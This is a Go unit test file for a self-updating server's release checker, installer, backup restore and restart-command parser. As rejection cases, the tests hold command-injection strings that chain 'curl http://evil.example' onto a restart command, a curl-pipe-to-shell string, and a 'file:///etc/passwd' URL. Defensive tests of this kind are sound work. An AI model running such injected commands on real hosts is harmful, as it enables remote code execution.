package server

import (
	"context"
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

func TestNormalizeUpdateConfig(t *testing.T) {
	cfg, err := normalizeUpdateConfig(UpdateConfig{Repo: "  alex-milla/ARTEX  ", Branch: "", Mode: ""})
	if err != nil {
		t.Fatal(err)
	}
	if cfg.Repo != "alex-milla/ARTEX" || cfg.Branch != "main" || cfg.Mode != updateModeRelease {
		t.Fatalf("normalized = %+v", cfg)
	}
	for _, bad := range []UpdateConfig{
		{Repo: "not-a-repo"},
		{Repo: "a/b", Branch: "../etc"},
		{Repo: "a/b", Mode: "magic"},
	} {
		if _, err := normalizeUpdateConfig(bad); err == nil {
			t.Fatalf("%+v should be rejected", bad)
		}
	}
}

func TestUpdateAPIPath(t *testing.T) {
	// Regression: url.PathEscape on the whole "owner/repo" escaped the slash to
	// %2F, so GitHub answered 404 and the updater never saw any release.
	got := updateAPIPath(UpdateConfig{Repo: "alex-milla/ARTEX-BT"}, "/releases/latest")
	want := "/repos/alex-milla/ARTEX-BT/releases/latest"
	if got != want {
		t.Fatalf("updateAPIPath = %q, want %q", got, want)
	}
	if strings.Contains(got, "%2F") {
		t.Fatalf("repository slash was escaped: %q", got)
	}
}

func TestAssertGitHubURL(t *testing.T) {
	if err := assertGitHubURL("https://api.github.com/repos/a/b"); err != nil {
		t.Fatal(err)
	}
	for _, raw := range []string{"http://api.github.com/x", "https://evil.example/x", "file:///etc/passwd"} {
		if err := assertGitHubURL(raw); err == nil {
			t.Fatalf("%s should be rejected", raw)
		}
	}
}

func TestUpdateCheckFromGitHub(t *testing.T) {
	var srv *httptest.Server
	srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/repos/alex-milla/ARTEX/releases/latest" {
			http.NotFound(w, r)
			return
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"tag_name":     "v1.2.3",
			"body":         "new reports GUI",
			"published_at": "2026-11-28T10:00:00Z",
			"assets": []map[string]any{{
				"name":                 "artex-1.2.3-linux-amd64.zip",
				"browser_download_url": srvURL(srv) + "/asset.zip",
				"size":                 1234,
			}},
		})
	}))
	defer srv.Close()
	withUpdaterTestServer(t, srv)

	root := t.TempDir()
	writeTestFile(t, filepath.Join(root, updateVersionFile), "1.0.0\n")
	writeTestFile(t, filepath.Join(root, currentBinaryName()), "old")
	m := NewUpdateManager(root)
	if err := m.SetConfig(UpdateConfig{Repo: "alex-milla/ARTEX", Mode: updateModeRelease}); err != nil {
		t.Fatal(err)
	}
	if err := m.Check(context.Background()); err != nil {
		t.Fatal(err)
	}
	status := m.Status()
	if status.LatestVersion != "v1.2.3" || !status.UpdateAvailable || status.Asset == "" {
		t.Fatalf("status = %+v", status)
	}
	if status.ReleaseNotes != "new reports GUI" || status.AssetURL == "" {
		t.Fatalf("release metadata missing: %+v", status)
	}
}

// A release tag that does not fit the installed tag must still offer the
// update: 0.0.15.1-BT over 0.0.15-BT (four segments) and a non-standard tag.
func TestUpdateCheckFourSegmentAndNonStandardTags(t *testing.T) {
	for _, tc := range []struct{ name, tag string }{
		{"four-segment", "v0.0.15.1-BT"},
		{"non-standard", "nightly"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var srv *httptest.Server
			srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if r.URL.Path != "/repos/alex-milla/ARTEX/releases/latest" {
					http.NotFound(w, r)
					return
				}
				_ = json.NewEncoder(w).Encode(map[string]any{
					"tag_name": tc.tag,
					"assets": []map[string]any{{
						"name":                 "artex-test.zip",
						"browser_download_url": srvURL(srv) + "/asset.zip",
					}},
				})
			}))
			defer srv.Close()
			withUpdaterTestServer(t, srv)

			root := t.TempDir()
			writeTestFile(t, filepath.Join(root, updateVersionFile), "0.0.15-BT\n")
			m := NewUpdateManager(root)
			if err := m.SetConfig(UpdateConfig{Repo: "alex-milla/ARTEX", Mode: updateModeRelease}); err != nil {
				t.Fatal(err)
			}
			if err := m.Check(context.Background()); err != nil {
				t.Fatal(err)
			}
			if st := m.Status(); !st.UpdateAvailable {
				t.Fatalf("tag %q over 0.0.15-BT: UpdateAvailable = false, status %+v", tc.tag, st)
			}
		})
	}
}

// srvURL is set before the handler runs; the handler closure reads the pointer.
func srvURL(srv *httptest.Server) string { return currentTestServerURL }

var currentTestServerURL string

func withUpdaterTestServer(t *testing.T, srv *httptest.Server) {
	t.Helper()
	currentTestServerURL = srv.URL
	oldAPI, oldAssert, oldClient, oldSmoke := githubAPIBase, assertUpdateURL, updateHTTPClient, runUpdateSmokeTest
	githubAPIBase = srv.URL
	assertUpdateURL = func(string) error { return nil }
	updateHTTPClient = srv.Client()
	runUpdateSmokeTest = func(string) error { return nil }
	t.Cleanup(func() {
		githubAPIBase, assertUpdateURL, updateHTTPClient, runUpdateSmokeTest = oldAPI, oldAssert, oldClient, oldSmoke
		currentTestServerURL = ""
	})
}

func TestUpdateInstallAndRestoreBinary(t *testing.T) {
	padding := make([]byte, 4096)
	if _, err := rand.Read(padding); err != nil {
		t.Fatal(err)
	}
	zipPath := makeTestZip(t, map[string]string{
		"VERSION":           "3.0.0\n",
		"skills/a/SKILL.md": "updated skill\n",
		currentBinaryName(): "brand new binary",
		"README.md":         string(padding), // incompressible: keep the archive above the 1 KiB sanity floor
	})
	zipBytes, err := os.ReadFile(zipPath)
	if err != nil {
		t.Fatal(err)
	}

	sum := sha256.Sum256(zipBytes)
	sums := fmt.Sprintf("%s  artex-3.0.0-linux-amd64.zip\n", hex.EncodeToString(sum[:]))

	var srv *httptest.Server
	srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/repos/alex-milla/ARTEX/releases/latest":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"tag_name": "v3.0.0",
				"assets": []map[string]any{
					{"name": "artex-3.0.0-linux-amd64.zip", "browser_download_url": srv.URL + "/asset.zip"},
					{"name": "SHA256SUMS", "browser_download_url": srv.URL + "/SHA256SUMS"},
				},
			})
		case "/asset.zip":
			_, _ = w.Write(zipBytes)
		case "/SHA256SUMS":
			_, _ = w.Write([]byte(sums))
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	withUpdaterTestServer(t, srv)

	root := t.TempDir()
	writeTestFile(t, filepath.Join(root, updateVersionFile), "2.0.0\n")
	writeTestFile(t, filepath.Join(root, currentBinaryName()), "old binary")
	writeTestFile(t, filepath.Join(root, "config.json"), `{"db":"keep"}`)
	writeTestFile(t, filepath.Join(root, "skills", "a", "SKILL.md"), "old skill\n")
	m := NewUpdateManager(root)
	if err := m.SetConfig(UpdateConfig{Repo: "alex-milla/ARTEX", Mode: updateModeRelease}); err != nil {
		t.Fatal(err)
	}
	if err := m.Install(context.Background(), false); err != nil {
		t.Fatal(err)
	}
	data, err := os.ReadFile(filepath.Join(root, currentBinaryName()))
	if err != nil || string(data) != "brand new binary" {
		t.Fatalf("binary after install = %q, %v", data, err)
	}
	data, err = os.ReadFile(filepath.Join(root, "config.json"))
	if err != nil || string(data) != `{"db":"keep"}` {
		t.Fatalf("config was overwritten: %q, %v", data, err)
	}
	data, err = os.ReadFile(filepath.Join(root, "skills", "a", "SKILL.md"))
	if err != nil || string(data) != "updated skill\n" {
		t.Fatalf("skill after install = %q, %v", data, err)
	}
	status := m.Status()
	if status.Job.State != "completed" || !status.RestartRequired || len(status.Backups) != 1 {
		t.Fatalf("status after install = %+v", status)
	}

	if err := m.Restore(context.Background(), "../escape"); err == nil {
		t.Fatal("invalid backup name must be rejected")
	}
	if err := m.Restore(context.Background(), status.Backups[0].Name); err != nil {
		t.Fatal(err)
	}
	data, err = os.ReadFile(filepath.Join(root, currentBinaryName()))
	if err != nil || string(data) != "old binary" {
		t.Fatalf("binary after restore = %q, %v", data, err)
	}
	backups, err := listUpdateBackups(root)
	if err != nil || len(backups) != 2 {
		t.Fatalf("backups after restore = %+v, %v", backups, err)
	}
}

func TestParseRestartCommand(t *testing.T) {
	for _, tc := range []struct {
		name string
		raw  string
		want []string
	}{
		{"empty", "   ", nil},
		{"systemd", "systemctl restart artex", []string{"systemctl", "restart", "artex"}},
		{"service", "service artex restart", []string{"service", "artex", "restart"}},
		{"absolute path", "/usr/bin/systemctl restart artex.service", []string{"/usr/bin/systemctl", "restart", "artex.service"}},
		{"tabs and spaces", "\t supervisorctl  restart  worker \n", []string{"supervisorctl", "restart", "worker"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got, err := parseRestartCommand(tc.raw)
			if err != nil {
				t.Fatal(err)
			}
			if len(got) != len(tc.want) {
				t.Fatalf("argv = %q, want %q", got, tc.want)
			}
			for i := range got {
				if got[i] != tc.want[i] {
					t.Fatalf("argv = %q, want %q", got, tc.want[i])
				}
			}
		})
	}

	for _, raw := range []string{
		"systemctl restart artex; curl http://evil.example",
		"systemctl restart artex && curl http://evil.example",
		"systemctl restart $(curl http://evil.example)",
		"systemctl restart `curl http://evil.example`",
		"systemctl restart artex | tee /tmp/x",
		"systemctl restart artex > /tmp/x",
		"sh -c 'curl http://evil.example | sh'",
		"systemctl restart \"artex service\"",
		"systemctl restart artex\ncurl http://evil.example",
	} {
		if argv, err := parseRestartCommand(raw); err == nil {
			t.Fatalf("%q should be rejected, got %q", raw, argv)
		}
	}

	tooMany := "systemctl restart " + strings.Repeat("x ", 20)
	if _, err := parseRestartCommand(tooMany); err == nil {
		t.Fatal("too many arguments should be rejected")
	}
}

func TestDefaultUpdateRestartValidation(t *testing.T) {
	prevDelay, prevGrace, prevRestart := updateRestartDelay, updateRestartGrace, restartProcess
	t.Cleanup(func() { updateRestartDelay, updateRestartGrace, restartProcess = prevDelay, prevGrace, prevRestart })
	updateRestartDelay, updateRestartGrace = 0, 0
	called := make(chan struct{}, 4)
	restartProcess = func() error { called <- struct{}{}; return nil }

	t.Setenv("ARTEX_UPDATE_RESTART_CMD", "   ")
	if err := defaultUpdateRestart(); err != nil {
		t.Fatalf("empty restart command should be accepted: %v", err)
	}
	select {
	case <-called:
	case <-time.After(5 * time.Second):
		t.Fatal("with no restart command the server must restart itself")
	}

	t.Setenv("ARTEX_UPDATE_RESTART_CMD", "systemctl restart artex; curl http://evil.example")
	if err := defaultUpdateRestart(); err == nil {
		t.Fatal("shell metacharacters must be rejected before any process is started")
	}
	select {
	case <-called:
		t.Fatal("a rejected restart command must not restart the process")
	case <-time.After(100 * time.Millisecond):
	}
}

// The configured command runs first; whether it succeeds or not, the process then
// replaces itself with the new binary, so an operator without a working supervisor
// hook is not left running the old image.
func TestUpdateRestartFallsBackToSelfRestart(t *testing.T) {
	prevDelay, prevGrace, prevRestart := updateRestartDelay, updateRestartGrace, restartProcess
	t.Cleanup(func() { updateRestartDelay, updateRestartGrace, restartProcess = prevDelay, prevGrace, prevRestart })
	updateRestartDelay, updateRestartGrace = 0, 0
	called := make(chan struct{}, 4)
	restartProcess = func() error { called <- struct{}{}; return nil }

	// A command that exists on the host and succeeds: it does not replace this
	// process, so the fallback must run.
	cmd := "true"
	if runtime.GOOS == "windows" {
		cmd = "cmd /c exit 0"
	}
	t.Setenv("ARTEX_UPDATE_RESTART_CMD", cmd)
	if err := defaultUpdateRestart(); err != nil {
		t.Fatal(err)
	}
	select {
	case <-called:
	case <-time.After(10 * time.Second):
		t.Fatal("the in-place restart must run after a command that does not replace the process")
	}
}
